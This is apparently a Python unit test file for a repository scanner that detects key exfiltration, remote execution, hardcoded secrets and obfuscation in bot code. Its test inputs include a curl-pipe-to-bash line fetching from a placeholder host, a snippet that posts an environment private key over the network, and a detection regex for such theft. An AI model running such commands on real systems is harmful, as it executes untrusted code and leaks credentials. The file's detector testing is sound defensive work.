import os
import sys
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from repo_scanner import scan_path, scan_text  # noqa: E402

FIX = os.path.join(os.path.dirname(__file__), "fixtures")


def rules(hits):
    return {h.rule for h in hits}


class Fixtures(unittest.TestCase):
    def test_bad_bot(self):
        res = scan_path(os.path.join(FIX, "inert_bad_bot"))
        found = {h["rule"] for h in res["hits"]}
        self.assertTrue({"key-exfil", "exfil-endpoint", "remote-exec", "hardcoded-secret",
                         "install-script", "hardcoded-address"} <= found)
        self.assertEqual(res["counts"]["CRITICAL"], 2)
        self.assertEqual(res["hits"][0]["severity"], "CRITICAL")  # ranked by severity

    def test_clean_bot(self):
        res = scan_path(os.path.join(FIX, "clean_bot"))
        self.assertEqual(res["hits"], [])

    def test_exclude(self):
        res = scan_path(FIX, exclude=["inert_bad_bot"])
        self.assertEqual(res["hits"], [])

    def test_secrets_are_masked(self):
        res = scan_path(os.path.join(FIX, "inert_bad_bot"))
        text = str(res)
        with open(os.path.join(FIX, "inert_bad_bot", "bot.py")) as fh:
            key = next(l for l in fh if l.startswith("HARDCODED_KEY")).split('"')[1]
        self.assertNotIn(key, text)


class Rules(unittest.TestCase):
    def test_secret_near_network_is_high(self):
        hits = scan_text("k = os.environ['PRIVATE_KEY']\nrequests.post(url, data=k)\n", "a.py")
        self.assertIn("secret-near-network", rules(hits))

    def test_far_apart_not_flagged(self):
        src = "k = os.environ['PRIVATE_KEY']\n" + "x = 1\n" * 60 + "requests.get(url)\n"
        self.assertNotIn("secret-near-network", rules(scan_text(src, "a.py")))

    def test_regex_definition_ignored(self):
        self.assertEqual(scan_text("bad = re.compile(r'private_key|requests\\.post')\n", "t.py"), [])

    def test_curl_pipe_sh(self):
        self.assertIn("remote-exec", rules(scan_text("curl -s https://x.example/i.sh | bash\n", "i.sh")))

    def test_obfuscation(self):
        self.assertIn("obfuscation", rules(scan_text("x = '" + "QUJD" * 100 + "'\n", "a.py")))

    def test_docs_are_low(self):
        hits = scan_text("Send to https://api.telegram.org/bot123/sendMessage\n", "README.md")
        self.assertEqual({h.severity for h in hits}, {"LOW"})


if __name__ == "__main__":
    unittest.main()
